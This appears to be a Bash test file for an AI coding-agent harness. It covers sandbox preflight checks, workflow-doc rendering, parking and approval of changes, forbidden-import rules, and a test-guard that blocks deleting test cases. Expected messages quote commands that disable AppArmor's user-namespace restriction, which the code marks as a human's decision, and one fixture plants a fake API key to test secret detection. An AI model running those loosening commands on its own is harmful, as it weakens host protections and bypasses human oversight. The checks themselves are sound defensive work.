  assert_contains "$notes" "샌드박스 루프(loop run): 통신 api.anthropic.com"
  assert_contains "$notes" "registry.npmjs.org"
  assert_contains "$notes" "repo.maven.apache.org"
  assert_contains "$notes" "~/.gradle"
  assert_contains "$notes" "~/.npm"
}

# 샌드박스를 켤 수 없는 곳이면 모델을 부르기 전에 멈춘다(claude 도 failIfUnavailable 로 멈추지만 먼저 알린다)
test_preflight_stops_sandbox_loop_where_it_cannot_run() {
  add_feature a "첫째" 'true'
  jq '.loop.headless.sandbox.enabled = true' .harness/project.json > p.tmp && mv p.tmp .harness/project.json && git commit -qam "샌드박스"
  local out
  out="$(PATH="$(fake_platform MINGW64_NT-10.0):$PATH" h feature preflight --json)"
  assert_eq "$(jq -r .ok <<<"$out")" "false"
  assert_contains "$(jq -r '.problems | join(" ")' <<<"$out")" "이 OS(MINGW64_NT-10.0)에서는 샌드박스를 켤 수 없다"
  out="$(PATH="$(fake_platform Linux with-tools):$PATH" h feature preflight --json)"
  assert_not_contains "$(jq -r '.problems | join(" ")' <<<"$out")" "샌드박스"
  # WSL1 은 uname -s 가 Linux 라도 멈춘다. WSL2 는 지나간다
  out="$(PATH="$(fake_platform Linux with-tools 4.4.0-19041-Microsoft):$PATH" h feature preflight --json)"
  assert_contains "$(jq -r '.problems | join(" ")' <<<"$out")" "WSL1 에서는 샌드박스를 켤 수 없다"
  out="$(PATH="$(fake_platform Linux with-tools 5.15.153.1-microsoft-standard-WSL2):$PATH" h feature preflight --json)"
  assert_not_contains "$(jq -r '.problems | join(" ")' <<<"$out")" "샌드박스"
}

# 패키지가 있어도 샌드박스가 돌지 못하면 모델을 부르기 전에 멈춘다(T35). 바깥 bwrap 이 못 돌면 AppArmor 제한 · 컨테이너 권한을,
#   바깥은 되는데 그 안에서 user namespace 를 한 겹 더 못 만들면(Claude Code 샌드박스의 seccomp 층이 쓴다) 고칠 길을 알린다.
#   맨 Ubuntu 24.04 실측: sysctl 만 끄면 모자라고 bwrap-userns-restrict 프로필도 내려야 돌았다 — 이 기계에 있는 것만 적는다
test_preflight_stops_when_bubblewrap_cannot_run() {
  add_feature a "첫째" 'true'
  jq '.loop.headless.sandbox.enabled = true' .harness/project.json > p.tmp && mv p.tmp .harness/project.json && git commit -qam "샌드박스"
  local platform sysctl profile out problems
  platform="$(fake_platform Linux with-tools)"
  printf '#!/bin/sh\nexit 0\n' > "$platform/unshare"; chmod +x "$platform/unshare"
  sysctl="$(mktemp)"; profile="$(mktemp)"
  # 바깥부터 못 돈다
  printf '#!/bin/sh\necho "bwrap: setting up uid map: Permission denied" >&2\nexit 1\n' > "$platform/bwrap"
  echo 1 > "$sysctl"
  out="$(PATH="$platform:$PATH" HARNESS_USERNS_SYSCTL="$sysctl" HARNESS_BWRAP_PROFILE="$profile" h feature preflight --json)"
  problems="$(jq -r '.problems | join(" ")' <<<"$out")"
  assert_eq "$(jq -r .ok <<<"$out")" "false"
  assert_contains "$problems" "bubblewrap 이 돌지 못한다(bwrap: setting up uid map: Permission denied) — AppArmor 가 권한 없는 user namespace 를 막는다"
  assert_contains "$problems" "sudo sysctl -w kernel.apparmor_restrict_unprivileged_userns=0 · sudo apparmor_parser -R $profile"
  assert_contains "$problems" "끄면 그 보호가 약해진다 — 사람이 정한다"
  echo 0 > "$sysctl"
  out="$(PATH="$platform:$PATH" HARNESS_USERNS_SYSCTL="$sysctl" HARNESS_BWRAP_PROFILE="$profile" h feature preflight --json)"
  assert_contains "$(jq -r '.problems | join(" ")' <<<"$out")" "권한 없는 컨테이너 안이면 namespace 를 만들 수 없다"
  # 바깥은 되는데 안쪽 한 겹이 안 된다(맨 Ubuntu 24.04 러너 그대로 · sysctl 만 끈 상태)
  printf '#!/bin/sh\ncase "$*" in *"-- unshare"*) echo "unshare: write failed /proc/self/uid_map: Operation not permitted" >&2; exit 1 ;; esac\nexit 0\n' > "$platform/bwrap"
  echo 1 > "$sysctl"
  problems="$(PATH="$platform:$PATH" HARNESS_USERNS_SYSCTL="$sysctl" HARNESS_BWRAP_PROFILE="$profile" h feature preflight --json | jq -r '.problems | join(" ")')"
  assert_contains "$problems" "bubblewrap 안에서 user namespace 를 한 겹 더 만들지 못한다(unshare: write failed /proc/self/uid_map: Operation not permitted)"
  assert_contains "$problems" "sudo sysctl -w kernel.apparmor_restrict_unprivileged_userns=0 · sudo apparmor_parser -R $profile"
  echo 0 > "$sysctl"
  problems="$(PATH="$platform:$PATH" HARNESS_USERNS_SYSCTL="$sysctl" HARNESS_BWRAP_PROFILE="$profile" h feature preflight --json | jq -r '.problems | join(" ")')"
  assert_contains "$problems" "돌게 하려면: sudo apparmor_parser -R $profile(" "(sysctl 을 이미 껐으면 프로필만)"
  assert_not_contains "$problems" "sysctl -w"
  rm -f "$sysctl" "$profile"
}

# ── 워크플로우 문서 (harness flow, docs/design/flow-docs.md) ─────────
# 흐름 정의 하나와 그 정의를 싣는 문서를 쓴다: write_flow_doc <폴더> <이름> <단계 수>
write_flow_doc() {
  local dir="$1" name="$2" n="$3" i steps="" list=""
  mkdir -p "$dir/flows"
  for i in $(seq 1 "$n"); do
    steps+="${steps:+,}{\"lane\":\"a\",\"title\":\"단계 $i\",\"text\":\"하는 일 $i\",\"why\":\"근거 $i\",\"code\":[\"src/math.js:add\",\"lib/workspaces.sh:set_feature_security_scope\"],\"out\":\"넘김 $i\"}"
    list+="$i. 단계 $i"$'\n'
  done
  local more='"edges":[],"exits":[{"from":1,"title":"멈춤","text":"실패하면","label":"실패"}]'
  [[ "$n" -ge 2 ]] && more="\"edges\":[{\"from\":$n,\"to\":1,\"label\":\"다시\"}],\"exits\":[{\"from\":[1,2],\"title\":\"멈춤\",\"text\":\"실패하면\",\"label\":\"실패\"}]"
  printf '{"title":"%s 흐름","summary":"요약","lanes":[{"id":"a","label":"앱","color":"blue"},{"id":"u","label":"사람","color":"orange","human":true}],"steps":[%s],%s}\n' "$name" "$steps" "$more" > "$dir/flows/$name.json"
  printf '# %s 흐름\n\n## 한 줄 요약\n\n%s 를 하면 무엇이 남는다.\n\n## 그림\n\n![개요](img/%s.svg)\n![자세히](img/%s.detail.svg)\n\n## 단계\n\n%s\n## 코드 단위 — 무엇을 왜\n\n### `src/math.js:add`\n\n왜.\n\n## 갈림길\n\n| 상황 | 어떻게 | 다음 |\n|---|---|---|\n| 실패 | 종료 코드 | 멈춤 |\n\n## 실제 예시\n\n```\n$ 명령\n출력\n```\n\n## 왜 이렇게 흐르나\n\n- 이유.\n' \
    "$name" "$name" "$name" "$name" "$list" > "$dir/$name.md"
}

# 정의에서 그림 두 장이 늘 같은 바이트로 나온다 — 게이트의 "그림이 최신인가" 는 다시 그려 견주는 것이라 이것이 깨지면 늘 실패한다
test_flow_render_draws_two_figures_deterministically() {
  write_flow_doc docs/workflows pay 3
  local out first
  out="$(h flow render pay)"
  assert_contains "$out" "✅ img/pay.svg · img/pay.detail.svg"
  assert_contains "$(head -1 docs/workflows/img/pay.svg)" '<svg xmlns="http://www.w3.org/2000/svg"'
  assert_contains "$(cat docs/workflows/img/pay.detail.svg)" ">왜</text>" "(자세히 그림에 왜 줄)"
  assert_contains "$(cat docs/workflows/img/pay.detail.svg)" "근거 2"
  assert_contains "$(cat docs/workflows/img/pay.svg)" ">넘김 1</text>" "(넘기는 것은 화살표 이름표)"
  first="$(cat docs/workflows/img/pay.svg docs/workflows/img/pay.detail.svg)"
  h flow render pay >/dev/null
  assert_eq "$(cat docs/workflows/img/pay.svg docs/workflows/img/pay.detail.svg)" "$first" "(다시 그려도 같다)"
  # 개요의 코드 위치는 폴더를 빼고, 긴 이름은 글자 가운데가 아니라 _ 뒤에서 끊는다
  assert_contains "$(cat docs/workflows/img/pay.svg)" ">workspaces.sh:set_</text>"
  assert_not_contains "$(cat docs/workflows/img/pay.svg)" ">lib/workspaces.sh"
  assert_contains "$(h flow check pay)" "✅ 워크플로우 문서: pay"
}

test_flow_check_requires_why_code_and_fresh_figures() {
  write_flow_doc docs/workflows pay 2
  jq '.steps[0].why = "" | .steps[1].code = [] | .lanes[0].color = "pink"' docs/workflows/flows/pay.json > t.json && mv t.json docs/workflows/flows/pay.json
  local out
  out="$(h flow render pay)"; assert_contains "$out" "그리지 않았다"
  assert_contains "$out" "단계 1: why 가 없다"
  assert_contains "$out" "단계 2: code 가 없다"
  assert_contains "$out" "color 는"
  assert_eq "$(ls docs/workflows/img 2>/dev/null | wc -l | tr -d ' ')" "0" "(문제가 있으면 그리지 않는다)"
  write_flow_doc docs/workflows pay 2
  h flow render pay >/dev/null
  jq '.steps[0].text = "바뀐 설명"' docs/workflows/flows/pay.json > t.json && mv t.json docs/workflows/flows/pay.json
  out="$(h flow check pay)"; assert_contains "$out" "img/pay.detail.svg 가 flows/pay.json 과 다르다"
  assert_not_contains "$out" "img/pay.svg 가" "(개요에는 설명이 없어 그대로다)"
  assert_exit 1 h flow check pay
  # 사람 역할의 단계는 code 가 없어도 된다
  jq '.steps[0].lane = "u" | .steps[0].code = null' docs/workflows/flows/pay.json > t.json && mv t.json docs/workflows/flows/pay.json
  h flow render pay >/dev/null
  assert_exit 0 h flow check pay
}

test_flow_check_matches_doc_sections_and_step_numbers() {
  write_flow_doc docs/workflows pay 3
  h flow render pay >/dev/null
  delete_lines "^3\. " docs/workflows/pay.md
  delete_lines "^## 실제 예시" docs/workflows/pay.md
  delete_lines "img/pay.detail.svg" docs/workflows/pay.md
  local out
  out="$(h flow check pay)"
  assert_contains "$out" "## 단계 의 번호 목록이 2줄인데 흐름(flows/pay.json)은 3단계다"
  assert_contains "$out" "절이 없다: ## 실제 예시"
  assert_contains "$out" "그림 img/pay.detail.svg 를 싣지 않았다"
  # 딸린 흐름(pay-refund)도 같은 문서가 싣는다. 단계 절의 ### 아래 번호는 본 흐름의 수에 세지 않는다
  write_flow_doc docs/workflows pay 3
  write_flow_doc /tmp/unused-$$ pay-refund 2; mv /tmp/unused-$$/flows/pay-refund.json docs/workflows/flows/; rm -rf /tmp/unused-$$
  h flow render pay >/dev/null
  assert_contains "$(h flow check pay)" "그림 img/pay-refund.svg 를 싣지 않았다"
  awk '/^## 코드 단위/ { print "### 환불\n\n1. 환불 접수\n2. 환불 완료\n\n![환불](img/pay-refund.svg) ![환불](img/pay-refund.detail.svg)\n" } { print }' docs/workflows/pay.md > t.md && mv t.md docs/workflows/pay.md
  assert_exit 0 h flow check pay
}

test_flow_index_keeps_order_and_adds_new_docs() {
  write_flow_doc docs/workflows zeta 1
  write_flow_doc docs/workflows alpha 1
  h flow render >/dev/null
  printf '# 목차\n\n머리말은 그대로 둔다.\n\n<!-- flow-index: harness flow index 가 만든다. 손으로 고치지 않는다 -->\n| 흐름 | 한 줄 요약 |\n|---|---|\n| [zeta 흐름](zeta.md) | 옛 줄 |\n<!-- /flow-index -->\n\n꼬리말.\n' > docs/workflows/README.md
  assert_contains "$(h flow check)" "README.md 의 목차가 문서와 다르다"
  h flow index >/dev/null
  local readme
  readme="$(cat docs/workflows/README.md)"
  assert_contains "$readme" "머리말은 그대로 둔다."
  assert_contains "$readme" "꼬리말."
  assert_contains "$readme" "| [zeta 흐름](zeta.md) | zeta 를 하면 무엇이 남는다. |"$'\n'"| [alpha 흐름](alpha.md) |" "(지금 순서를 지키고 새 문서는 뒤에)"
  assert_exit 0 h flow check
  # 어느 문서에도 실리지 않은 흐름
  write_flow_doc /tmp/unused-$$ lone 1; mv /tmp/unused-$$/flows/lone.json docs/workflows/flows/; rm -rf /tmp/unused-$$
  h flow render lone >/dev/null 2>&1
  assert_contains "$(h flow check)" "flows/lone.json: 어느 문서도 이 그림을 싣지 않았다"
}

# 선택 기능(flow-docs)을 켜면, 상세 설계에 처리 흐름이 있는 기능만 구현 지시문 · 게이트 · 대조표가 워크플로우 문서를 요구한다
test_flow_docs_option_covers_prompt_gate_and_checklist() {
  mkdir -p docs/design/g
  printf '# 설계 묶음: g\n' > docs/design/g/README.md
  printf '# order\n\n## 처리 흐름\n\n사용자 → 주문 API → 저장\n' > docs/design/g/order.md
  printf '# conf\n\n## 처리 흐름\n\n없음 — 설정 파일 하나\n' > docs/design/g/conf.md
  git add -A && git commit -qm design
  h feature add --id order --desc "주문" --acceptance 'grep -q order src/math.js' --design docs/design/g/order.md >/dev/null 2>&1
  h feature add --id conf --desc "설정" --acceptance 'true' --design docs/design/g/conf.md >/dev/null 2>&1
  git add -A && git commit -qm ledger
  assert_not_contains "$(h prompt implement order 2>/dev/null)" "[워크플로우 문서" "(꺼져 있으면 아무 기능에도 없다)"
  h options on flow-docs >/dev/null 2>&1; git commit -qam "flow-docs"
  assert_contains "$(h prompt implement order 2>/dev/null)" "[워크플로우 문서"
  assert_contains "$(h prompt implement order 2>/dev/null)" "flow render order"
  assert_not_contains "$(h prompt implement conf 2>/dev/null)" "[워크플로우 문서" "(처리 흐름이 없음 — 이유)"
  echo '// order' >> src/math.js
  local out
  out="$(h feature verify order 2>&1)"
  assert_contains "$out" "워크플로우 문서 실패"
  assert_contains "$out" "flows/order.json 이 없다"
  write_flow_doc docs/workflows order 2
  h flow render order >/dev/null
  assert_exit 0 h feature verify order
  assert_contains "$(h prompt review order 2>/dev/null)" "- DOC: 워크플로우 문서"
  assert_not_contains "$(h prompt review conf 2>/dev/null)" "- DOC:"
  # 대조표 판정도 같은 항목을 요구한다 — DOC 를 빼면 빠진 항목으로 반려
  h feature review order --verdict-json '{"checks":[{"id":"REQ","result":"kept"},{"id":"REG","result":"kept"}],"summary":"x"}' >/dev/null 2>&1
  assert_contains "$(field_of order lastFailure)$(field_of order lastReview)" "DOC"
}

# jq 1.6(Ubuntu 22.04 기본)은 예약어를 변수 · 함수 이름으로 받지 않는다 — $label 하나로 그림 도구 전체가 컴파일되지 않았다
#   (docs/troubleshooting/T14). 1.7 에서만 시험하면 드러나지 않으니 이름을 직접 본다. .label 같은 필드 접근은 1.6 에서도 된다.
test_jq_programs_avoid_names_jq16_rejects() {
  local hits
  hits="$(grep -nE '\$(label|if|then|elif|else|end|as|def|reduce|foreach|try|catch|import|include|and|or|not)\b|def (label|if|then|else|end|reduce|foreach|try|catch|and|or|not)\b' "$ROOT"/lib/*.jq || true)"
  assert_eq "$hits" "" "(jq 1.6 이 거부하는 이름)"
}

# ── 옮긴 파일 · 끝 점검의 한꺼번에 깨짐 (현장 보고 AA7, docs/troubleshooting/T17) ─────
# 보관(park)이 옮긴 파일을 되돌릴 때 옛 경로를 되살리고 새 경로(와 빈 폴더)를 치운다. 승인하면 옮김이 다시 적용된다.
#   git diff 의 이름 변경 감지가 켜져 있으면 옮긴 파일이 R 로 나와 A · D 어디에도 들지 않아 반만 되돌렸다.
test_park_restores_moved_file_in_ledger_mode() {
  use_ledger_mode
  mkdir -p src/old && printf 'export const pay = 1;\n// a\n// b\n// c\n' > src/old/payment.js
  git add -A && git commit -qm "옛 자리" && h baseline save >/dev/null 2>&1
  add_feature mv "옮기기" 'test -f src/shared/payment.js'
  mkdir -p src/shared && mv src/old/payment.js src/shared/payment.js
  verify_and_review mv; h feature record mv >/dev/null 2>&1
  assert_eq "$(status_of mv)" "awaiting-approval"
  assert_eq "$(cat src/old/payment.js 2>/dev/null | head -1)" "export const pay = 1;" "(옛 경로를 되살린다)"
  assert_eq "$(ls src/shared 2>/dev/null)" "" "(새 경로를 치운다)"
  assert_eq "$([[ -d src/shared ]] && echo 남음)" "" "(비게 된 폴더도 치운다)"
  assert_exit 0 h feature approve mv
  assert_eq "$(status_of mv)" "passing"
  assert_eq "$([[ -f src/shared/payment.js && ! -e src/old/payment.js ]] && echo 옮김)" "옮김" "(승인하면 옮김이 다시 적용된다)"
}

test_park_restores_moved_file_in_commit_mode() {
  mkdir -p src/old && printf 'export const pay = 1;\n// a\n// b\n// c\n' > src/old/payment.js
  git add -A && git commit -qm "옛 자리"
  add_feature mv "옮기기" 'test -f src/shared/payment.js'
  mkdir -p src/shared && git mv src/old/payment.js src/shared/payment.js
  verify_and_review mv; h feature record mv >/dev/null 2>&1
  assert_eq "$(status_of mv)" "awaiting-approval"
  assert_eq "$(git status --porcelain -- src)" "" "(커밋 운용은 트리 전체를 되돌린다)"
  assert_exit 0 h feature approve mv
  assert_eq "$([[ -f src/shared/payment.js && ! -e src/old/payment.js ]] && echo 옮김)" "옮김"
}

# 보관 뒤 범위 안이 기준과 다르면(되돌리지 못한 파일) 보관본을 두고 멈춘다 — 반만 되돌린 트리로 drift · audit 이 돌지 않게
test_park_stops_when_tree_is_not_restored() {
  [[ "$WINDOWS_SHELL" -eq 1 ]] && return 0   # 폴더 쓰기 금지(chmod)가 Git Bash 에서 듣지 않는다
  use_ledger_mode
  add_feature pay "결제" 'grep -q ok src/locked/payment.js'
  mkdir -p src/locked && echo 'export const ok = 1;' > src/locked/payment.js
  verify_and_review pay
  chmod a-w src/locked   # 새 파일을 지우지 못하게 한다
  local out
  out="$(h feature record pay 2>&1)"
  chmod u+w src/locked
  assert_contains "$out" "보관한 뒤에도 트리가 기준과 다르다: src/locked/payment.js"
  assert_contains "$out" "pay 의 변경을 보관하지 못했다"
  assert_eq "$(parked_ref_of pay)" "" "(원장에 보관을 적지 않는다)"
  assert_contains "$(cat .harness/parked/pay.patch)" "+export const ok = 1;" "(보관본은 남긴다)"
}

# 끝 점검에서 한도(loop.auditReopenLimit)보다 많은 통과 기능이 한꺼번에 깨지면 다시 열지 않고 사람에게 넘긴다
test_audit_does_not_reopen_mass_failures() {
  jq '.loop.auditReopenLimit = 2' .harness/project.json > p.tmp && mv p.tmp .harness/project.json && git commit -qam "한도 2"
  local id
  for id in a b c; do
    add_feature "$id" "기능 $id" 'test ! -e .git/BROKEN'
    echo "// $id" >> src/math.js
    verify_and_review "$id"; h feature record "$id" >/dev/null 2>&1
  done
  touch .git/BROKEN   # 트리 · 환경이 깨진 것처럼 — 셋 다 깨진다
  local out
  out="$(h feature audit --json 2>/dev/null)"
  assert_eq "$(jq -c .suspect <<<"$out")" '["a","b","c"]'
  assert_eq "$(jq -c .regressed <<<"$out")" '[]'
  assert_eq "$(status_of a)$(status_of b)$(status_of c)" "passingpassingpassing" "(다시 열지 않는다)"
  assert_exit 1 h feature audit
  assert_contains "$(h feature audit 2>&1)" "통과 기능 3개가 한꺼번에 깨졌다(한도 2)"
  h trace report >/dev/null 2>&1
  assert_contains "$(cat .harness/runs/report.md)" "통과 기능 3개가 한꺼번에 깨져 다시 열지 않았다"
  # 한도 안이면 예전처럼 다시 연다
  jq '.loop.auditReopenLimit = 5' .harness/project.json > p.tmp && mv p.tmp .harness/project.json
  h feature audit >/dev/null 2>&1
  assert_eq "$(status_of a)" "pending"
  rm .git/BROKEN
}

# 커밋 전 check(--staged)가 옮긴 파일도 새 경로로 본다 — R 은 --diff-filter=ACM 에 들지 않았다
test_check_staged_covers_renamed_files() {
  mkdir -p src/old && { echo 'export const a = 1;'; for i in $(seq 1 30); do echo "export const v$i = $i;"; done; } > src/old/a.js
  git add -A && git commit -qm "옛 자리"
  mkdir -p src/new && git mv src/old/a.js src/new/a.js
  echo 'const API_KEY = "sk-live-1234567890abcdef1234567890abcdef";' >> src/new/a.js
  git add -A
  assert_contains "$(git -c diff.renames=true diff --cached --name-status)" "R" "(git 이 이름 변경으로 본다 — 이 시험의 전제)"
  assert_exit 1 h check --staged
}

# ── 커밋 운용에서 원장 쓰기는 커밋 전에 (워크플로우 문서를 쓰며 찾음) ─────────
# 승인: 보관 표시(parked)를 지운 원장이 승인 커밋에 담긴다 — 커밋 뒤에 지우면 커밋된 원장이 지운 브랜치를 가리키고 트리에 수정이 남았다
test_approve_commits_ledger_without_parked_mark() {
  add_feature pay "결제" 'grep -q "ok" src/payment.js'
  echo 'export const pay = () => "ok";' > src/payment.js
  verify_and_review pay; h feature record pay >/dev/null 2>&1
  assert_eq "$(parked_ref_of pay)" "harness/pay"
  # 기록(커밋)이 실패하면 보관 표시를 되살린다 — 보관본으로 되돌릴 수 있어야 한다
  mkdir -p .git/fail-hooks && printf '#!/bin/sh\nexit 1\n' > .git/fail-hooks/pre-commit && chmod +x .git/fail-hooks/pre-commit
  git config core.hooksPath .git/fail-hooks
  assert_exit 1 h feature approve pay
  assert_eq "$(status_of pay)" "awaiting-approval"
  assert_eq "$(parked_ref_of pay)" "harness/pay" "(커밋이 실패하면 보관 표시를 되살린다)"
  git config --unset core.hooksPath
  assert_exit 0 h feature approve pay
  assert_eq "$(status_of pay)" "passing"
  assert_eq "$(git status --porcelain)" "" "(승인 뒤 원장 수정이 남지 않는다)"
  assert_eq "$(git show HEAD:.harness/features.json | jq -r '.features[] | select(.id == "pay") | .parked')" "null" "(승인 커밋의 원장에 보관 표시가 없다)"
  assert_eq "$(git branch --list harness/pay)" "" "(보관 브랜치는 지운다)"
}

# 경량 모드 · 커밋 운용: 검토 전 표시와 기록 전후 트리가 기록 커밋에 담긴다. 묶음 검증이 그 diff 로 이 기능의 변경을 본다
test_light_record_in_commit_mode_leaves_clean_tree() {
  jq '.loop.mode = "light"' .harness/project.json > p.tmp && mv p.tmp .harness/project.json && git commit -qam "경량"
  add_feature sub "빼기" 'grep -q "sub" src/math.js'
  echo 'export const sub = (a, b) => a - b;' >> src/math.js
  assert_exit 0 h feature record sub
  assert_eq "$(git status --porcelain)" "" "(기록 뒤 원장 수정이 남지 않는다)"
  assert_eq "$(field_of sub unreviewed)" "true"
  local from to
  from="$(field_of sub recordedChange | jq -r .from)"; to="$(field_of sub recordedChange | jq -r .to)"
  assert_contains "$(git diff "$from" "$to" -- src/math.js)" "+export const sub" "(기록 전후 트리의 diff 가 이 기능의 변경이다)"
  assert_contains "$(h review --batch-context 2>/dev/null)" "+export const sub"
}

# 범위 없는 기능을 보관할 때 시도를 시작하기 전부터 있던 변경(사람이 만든 추적 전 문서)은 남긴다 — 판단 대기 보관이 쓸어 가 지웠다(현장 보고 AA5)
test_park_keeps_changes_made_before_the_attempt_started() {
  local mode
  for mode in ledger commit; do
    [[ "$mode" == ledger ]] && use_ledger_mode
    [[ "$mode" == commit ]] && { jq '.loop.autoCommit = true' .harness/project.json > p && mv p .harness/project.json; }
    git add -A && git commit -qm "모드 $mode" >/dev/null 2>&1; h baseline save >/dev/null 2>&1
    add_feature "q$mode" "질문" 'true'
    mkdir -p docs/notes && echo "사람이 쓴 문서 ($mode)" > docs/notes/human.md   # 시도 전에 사람이 만들었다(추적 전)
    h feature start "q$mode" >/dev/null
    echo "export const q = 1; // $mode" > "src/q$mode.js"                       # 이 시도의 변경
    local out
    out="$(h feature ask "q$mode" --question "어느 쪽?" 2>&1)"
    assert_eq "$(cat docs/notes/human.md 2>/dev/null)" "사람이 쓴 문서 ($mode)" "($mode: 시작 전부터 있던 문서는 남긴다)"
    assert_eq "$(test -e "src/q$mode.js" && echo left || echo parked)" "parked" "($mode: 이 시도의 변경은 보관한다)"
    assert_contains "$out" "시도를 시작하기 전부터 있던 변경은 보관하지 않고 남겼다: docs/notes/human.md"
    rm -rf docs/notes
    # 파일을 바꾸지 않은 판단 요청은 보관할 것이 없다
    add_feature "r$mode" "질문2" 'true'
    h feature start "r$mode" >/dev/null
    h feature ask "r$mode" --question "또?" >/dev/null 2>&1
    assert_eq "$(parked_ref_of "r$mode")" "" "($mode: 바꾼 것이 없으면 보관본이 없다)"
  done
}

# 보관본 승인 때 공용 기록(rules.driftIgnore)만 걸리면 양쪽 줄을 모두 남겨 합친다. 보관본이 새로 만든 파일은 다른 구현자에게 알린다(현장 보고 AA4)
test_approve_merges_shared_records_and_warns_about_parked_files() {
  use_ledger_mode
  jq '.rules.driftIgnore = ["docs/log/README.md"]' .harness/project.json > p && mv p .harness/project.json
  mkdir -p docs/log && printf '# 목차\n\n| 번호 | 제목 |\n|---|---|\n| T1 | 처음 |\n' > docs/log/README.md
  git add -A && git commit -qm "목차" && h baseline save >/dev/null 2>&1
  add_feature pay "결제" 'grep -q ok src/payment.js'
  add_feature other "다른 것" 'true'
  add_feature third "셋째" 'true'
  echo 'export const ok = 1;' > src/payment.js
  echo '| T2 | 결제 |' >> docs/log/README.md; echo "# T2" > docs/log/T2-pay.md
  h feature claim pay --files src/payment.js,docs/log/README.md,docs/log/T2-pay.md >/dev/null
  verify_and_review pay; h feature record pay >/dev/null 2>&1
  assert_eq "$(status_of pay)" "awaiting-approval"
  assert_contains "$(h prompt implement third 2>/dev/null)" "- docs/log/T2-pay.md" "(보관본이 새로 만든 파일을 알린다)"
  # 보관된 사이 다른 기능이 같은 목차에 줄을 더하고 기록됐다
  echo '| T3 | 다른 것 |' >> docs/log/README.md
  h feature claim other --files docs/log/README.md >/dev/null
  verify_and_review other; h feature record other >/dev/null 2>&1
  assert_eq "$(status_of other)" "passing"
  local out
  out="$(h feature approve pay 2>&1)"
  assert_eq "$(status_of pay)" "passing" "(목차만 걸리면 합쳐서 승인한다: $out)"
  assert_contains "$(cat docs/log/README.md)" "| T2 | 결제 |"
  assert_contains "$(cat docs/log/README.md)" "| T3 | 다른 것 |"
  assert_eq "$(cat src/payment.js)" "export const ok = 1;"
}

# 보관이 작업 트리만 되돌리고 인덱스를 두면, 구현자가 git mv 로 올린 이름 변경이 "RD 옛 -> 새" · "?? 옛" 으로 남았다(현장 보고 AB1)
test_park_unstages_what_the_attempt_staged() {
  local mode
  for mode in ledger commit; do
    [[ "$mode" == ledger ]] && use_ledger_mode
    [[ "$mode" == commit ]] && { jq '.loop.autoCommit = true' .harness/project.json > p && mv p .harness/project.json; }
    mkdir -p "src/$mode" && printf 'export const e = 1;\n// a\n// b\n// c\n' > "src/$mode/error.tsx"
    git add -A && git commit -qm "모드 $mode" && h baseline save >/dev/null 2>&1
    add_feature "mv$mode" "옮기기" 'false'
    h feature start "mv$mode" >/dev/null
    mkdir -p "src/$mode/(user)" && git mv "src/$mode/error.tsx" "src/$mode/(user)/error.tsx"
    h feature verify "mv$mode" >/dev/null 2>&1; h feature verify "mv$mode" >/dev/null 2>&1
    assert_eq "$(status_of "mv$mode")" "blocked"
    assert_eq "$(git status --porcelain -- src)" "" "($mode: 보관 뒤 인덱스 · 작업 트리 모두 깨끗하다)"
    assert_contains "$(cat .harness/parked/mv$mode.patch 2>/dev/null; git diff --name-only --no-renames "harness/mv$mode^" "harness/mv$mode" 2>/dev/null)" "(user)/error.tsx" "($mode: 옮김은 보관본에)"
  done
}

# 커밋이 없는 저장소에서는 스테이징이 사람이 파일을 남기는 자리일 수 있어 보관이 인덱스를 건드리지 않는다(현장 보고 A)
test_park_keeps_index_without_head_commit() {
  use_ledger_mode
  add_feature x "엑스" 'false'
  echo 'export const keep = 1;' > src/keep.js && git add src/keep.js
  drop_all_commits
  h feature start x >/dev/null
  echo 'export const x = 1;' > src/x.js
  h feature verify x >/dev/null 2>&1; h feature verify x >/dev/null 2>&1
  assert_contains "$(git status --porcelain -- src/keep.js)" "A  src/keep.js" "(스테이징한 파일은 그대로)"
}

# 금지 규칙은 소스에만 건다. everyFile 을 적은 규칙은 문서 · 설정도 본다 — files 가 "*" 여도 .md 가 규칙에 닿지 않았다(현장 보고 AA6)
test_forbidden_rule_with_every_file_checks_docs() {
  jq '.rules.forbiddenImports = [
        {id: "no-trace", files: "*", pattern: "흔적문구", message: "흔적", severity: "block", everyFile: true},
        {id: "no-infra", files: "*", pattern: "import infra", message: "의존성", severity: "block"}]' .harness/project.json > p.tmp \
    && mv p.tmp .harness/project.json && git add -A && git commit -qm "규칙"
  mkdir -p docs && printf '# 문서\n흔적문구 가 들어갔다\n예: import infra 는 쓰지 않는다\n' > docs/note.md
  printf '\x00\x01흔적문구' > docs/blob.bin
  local out
  out="$(h check 2>&1)"
  assert_contains "$out" "⛔ [import:no-trace] docs/note.md"
  assert_not_contains "$out" "no-infra] docs/note.md" "(everyFile 이 없는 규칙은 문서에 걸지 않는다)"
  assert_not_contains "$out" "docs/blob.bin" "(바이너리는 보지 않는다)"
  assert_exit 1 h check
  printf '# 문서\n깨끗하다\n' > docs/note.md; rm docs/blob.bin
  assert_contains "$(h check 2>&1)" "소스 밖 1개는 everyFile 금지 규칙만"
  # 소스에는 두 규칙 모두
  echo '// 흔적문구' >> src/math.js
  assert_contains "$(h check 2>&1)" "⛔ [import:no-trace] src/math.js"
}

# 시험 러너 self-canary — 없는 함수를 부르는 시험이 ✓ 로 지나가지 않는다(위 ERR 트랩)
test_runner_catches_calls_to_missing_functions() {
  local out
  out="$( CURRENT_TEST_FAILED=0; no_such_assert_fn "a" "b" 2>/dev/null; echo "실패표시=$CURRENT_TEST_FAILED" )"
  assert_contains "$out" "없는 명령 · 함수를 불렀다(종료 127)"
  assert_contains "$out" "실패표시=1"
}

# test-guard 의 "케이스 합계 감소" — 단언 수는 그대로 두고 케이스만 지워도 막는다. 지금까지는 케이스를 지우면 단언도 같이 줄어
#   단언 검사에 먼저 걸려, 케이스 검사를 꺼도 시험이 모두 통과했다(가드 변이 M08, docs/research/anneal.md)
test_guard_fails_when_case_removed_keeping_assertions() {
  printf 'test("adds", () => {\n  expect(add(1, 2)).toBe(3);\n});\ntest("zero", () => {\n  expect(add(0, 0)).toBe(0);\n});\n' > tests/math.test.js
  git add -A && git commit -qm "케이스 둘"
  printf 'test("adds", () => {\n  expect(add(1, 2)).toBe(3);\n  expect(add(0, 0)).toBe(0);\n});\n' > tests/math.test.js   # 케이스 2 → 1, 단언 2 → 2
  assert_exit 1 h test-guard
  assert_contains "$(h test-guard 2>&1)" "케이스"
}

# blind 검증 — 검증 지시문에 앞 시도의 실패 사유 · 앞 검증자의 메모가 들어가지 않는다. 새 검증자는 지금 코드만 본다
#   (mosonlab/anneal 은 "blind" 검토가 실제로는 앞 단계 출력을 받던 것을 v0.2.0 에서 고쳤다 — docs/research/anneal.md)
test_review_prompt_is_blind_to_prior_attempts() {
